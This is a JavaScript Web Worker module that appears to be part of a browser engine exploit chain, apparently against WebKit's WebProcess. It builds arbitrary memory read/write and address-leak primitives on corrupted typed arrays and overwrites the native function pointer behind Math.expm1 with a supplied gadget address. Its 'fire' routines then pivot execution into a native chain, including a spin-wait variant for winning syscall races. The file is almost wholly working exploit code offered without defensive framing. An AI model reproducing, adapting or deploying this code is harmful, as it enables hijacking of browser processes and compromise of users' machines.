"use strict";

let marker_arr = new Uint32Array(new ArrayBuffer(0x10));

const transfer = [];

let leakObj = null;
let master = null;
let victim = null;

let leakLo = 0, leakHi = 0;
let wired = false;

let pivotObj = null;
let execLo = 0, execHi = 0;
let origLo = 0, origHi = 0;
let armed = false;

const VECTOR_OFF = 0x10;
const INLINE_OFF = 0x10;
const M_FUNCTION = 0x28;
const EXECUTABLE = 0x18;

function view(lo, hi) {
    if (!wired) throw new Error("worker arw is not wired yet");
    master[VECTOR_OFF / 4] = lo >>> 0;
    master[VECTOR_OFF / 4 + 1] = hi >>> 0;
    return victim;
}

function at(a, n) {
    const l = (a[0] >>> 0) + n;
    return l > 0xffffffff
        ? [(l - 0x100000000) >>> 0, (a[1] + 1) >>> 0]
        : [l >>> 0, a[1] >>> 0];
}
function rd8(lo, hi) {
    const dv = view(lo, hi);
    return [dv.getUint32(0, true), dv.getUint32(4, true)];
}
function wr8(lo, hi, vlo, vhi) {
    const dv = view(lo, hi);
    dv.setUint32(0, vlo >>> 0, true);
    dv.setUint32(4, vhi >>> 0, true);
}
function addrofRaw(obj) {
    leakObj.obj = obj;
    const dv = view(leakLo, leakHi);
    const a = [dv.getUint32(INLINE_OFF, true), dv.getUint32(INLINE_OFF + 4, true)];
    leakObj.obj = null;
    return a;
}

const api = {
    ping() {
        return "pong";
    },

    init(sentLo, sentHi) {
        leakObj = { obj: null };
        master = new Uint32Array(6);
        victim = new DataView(new ArrayBuffer(0x30));

        marker_arr[0] = sentLo >>> 0;
        marker_arr[1] = sentHi >>> 0;
        marker_arr[2] = 0x5a5a5a5a;
        marker_arr[3] = 0xa5a5a5a5;

        marker_arr.leak = leakObj;
        marker_arr.master = master;
        marker_arr.victim = victim;

        transfer.push(marker_arr.buffer);
        return marker_arr;
    },

    setup(lo, hi) {
        pivotObj = {};
        leakLo = lo >>> 0;
        leakHi = hi >>> 0;
        wired = true;

        const dv = view(leakLo, leakHi);
        const h0 = dv.getUint32(0, true), h1 = dv.getUint32(4, true);
        if (h0 === 0 && h1 === 0) {
            wired = false;
            throw new Error("leak cell header reads zero -- the wire did not take");
        }
        return [h0, h1];
    },

    readU32(lo, hi, count) {
        if (count < 1 || count * 4 > 0x30) throw new Error("count out of range");
        const dv = view(lo, hi);
        const out = [];
        for (let i = 0; i < count; ++i) out.push(dv.getUint32(i * 4, true));
        return out;
    },

    writeU32(lo, hi, values) {
        if (values.length * 4 > 0x30) throw new Error("too many values");
        const dv = view(lo, hi);
        for (let i = 0; i < values.length; ++i)
            dv.setUint32(i * 4, values[i] >>> 0, true);
        return values.length;
    },

    addrof(which) {
        return addrofRaw(which === "master" ? master
            : which === "victim" ? victim
            : which === "leak" ? leakObj
            : which === "pivot" ? pivotObj
            : which === "expm1" ? Math.expm1
            : marker_arr);
    },

    armPivot(g0lo, g0hi) {
        if (armed) throw new Error("already armed");
        const fn = addrofRaw(Math.expm1);
        const exAt = at(fn, EXECUTABLE);
        const ex = rd8(exAt[0], exAt[1]);
        if (ex[0] === 0 && ex[1] === 0)
            throw new Error("expm1 executable pointer reads zero");
        execLo = ex[0]; execHi = ex[1];

        const mf = at([execLo, execHi], M_FUNCTION);
        const orig = rd8(mf[0], mf[1]);
        if (orig[0] === 0 && orig[1] === 0)
            throw new Error("expm1 m_function reads zero");
        origLo = orig[0]; origHi = orig[1];

        wr8(mf[0], mf[1], g0lo, g0hi);
        const back = rd8(mf[0], mf[1]);
        if ((back[0] >>> 0) !== (g0lo >>> 0) || (back[1] >>> 0) !== (g0hi >>> 0)) {
            wr8(mf[0], mf[1], origLo, origHi);
            throw new Error("m_function did not take the write");
        }
        armed = true;
        return { exec: [execLo, execHi], orig: [origLo, origHi] };
    },

    fireN(sLo, sHi, n) {
        if (!armed) throw new Error("pivot is not armed");
        const pa = addrofRaw(pivotObj);
        const saved = rd8(pa[0], pa[1]);
        let fired = 0;
        for (let i = 0; i < n; ++i) {
            wr8(pa[0], pa[1], sLo, sHi);
            Math.expm1(pivotObj);
            fired++;
        }
        wr8(pa[0], pa[1], saved[0], saved[1]);
        return fired;
    },

    fireAB(aLo, aHi, bLo, bHi, n) {
        if (!armed) throw new Error("pivot is not armed");
        const pa = addrofRaw(pivotObj);
        const saved = rd8(pa[0], pa[1]);
        let fired = 0;
        for (let i = 0; i < n; ++i) {
            wr8(pa[0], pa[1], aLo, aHi);
            Math.expm1(pivotObj);
            wr8(pa[0], pa[1], bLo, bHi);
            Math.expm1(pivotObj);
            fired += 2;
        }
        wr8(pa[0], pa[1], saved[0], saved[1]);
        return fired;
    },

    fire(sLo, sHi) {
        if (!armed) throw new Error("pivot is not armed");
        const pa = addrofRaw(pivotObj);
        const saved = rd8(pa[0], pa[1]);
        wr8(pa[0], pa[1], sLo, sHi);
        Math.expm1(pivotObj);
        wr8(pa[0], pa[1], saved[0], saved[1]);
        return true;
    },

    // Wait on a word owned by the main WebProcess, then pivot immediately.
    // This removes the JavaScript/message-loop gap from two-thread syscall
    // races.  The ready word lets the main thread prove that the worker is
    // already polling before it enters its native chain.
    fireWhenU32(flagLo, flagHi, want, readyLo, readyHi,
                sLo, sHi, timeoutMs) {
        if (!armed) throw new Error("pivot is not armed");
        timeoutMs = (timeoutMs | 0) || 2000;
        view(readyLo >>> 0, readyHi >>> 0).setUint32(0, 1, true);
        const flag = view(flagLo >>> 0, flagHi >>> 0);
        const deadline = Date.now() + timeoutMs;
        let spins = 0;
        const maxSpins = Math.max(250000,
            Math.min(25000000, timeoutMs * 100000));
        while (spins++ < maxSpins && Date.now() < deadline) {
            if ((flag.getUint32(0, true) >>> 0) === (want >>> 0)) {
                api.fire(sLo >>> 0, sHi >>> 0);
                return { fired: true, timedOut: false };
            }
        }
        return { fired: false, timedOut: true,
                 iterationCap: spins >= maxSpins };
    },

    disarm() {
        if (!armed) return { restored: false, expm1: null };
        const mf = at([execLo, execHi], M_FUNCTION);
        wr8(mf[0], mf[1], origLo, origHi);
        const back = rd8(mf[0], mf[1]);
        armed = false;
        const ok = (back[0] >>> 0) === (origLo >>> 0)
                && (back[1] >>> 0) === (origHi >>> 0);
        return { restored: ok, mFunction: back, expm1: Math.expm1(1) };
    },

    release() {
        marker_arr = null;
        return true;
    },

    spin() {

        const sink = new Uint32Array(4);
        let x = 1;
        for (;;) {
            x = (x * 1103515245 + 12345) >>> 0;
            sink[x & 3] = x;
        }
    },
};

self.onmessage = function (e) {
    const d = e.data || {};
    const id = d.id, name = d.name, args = d.args || [];
    let out;
    try {
        const fn = api[name];
        if (typeof fn !== "function") throw new Error("unknown function " + name);
        out = { id: id, type: "ret", value: fn.apply(api, args) };
    } catch (err) {
        out = { id: id, type: "err", value: (err && err.message) ? err.message : String(err) };
    }
    if (transfer.length) {
        self.postMessage(out, transfer);
        transfer.length = 0;
    } else {
        self.postMessage(out);
    }
};
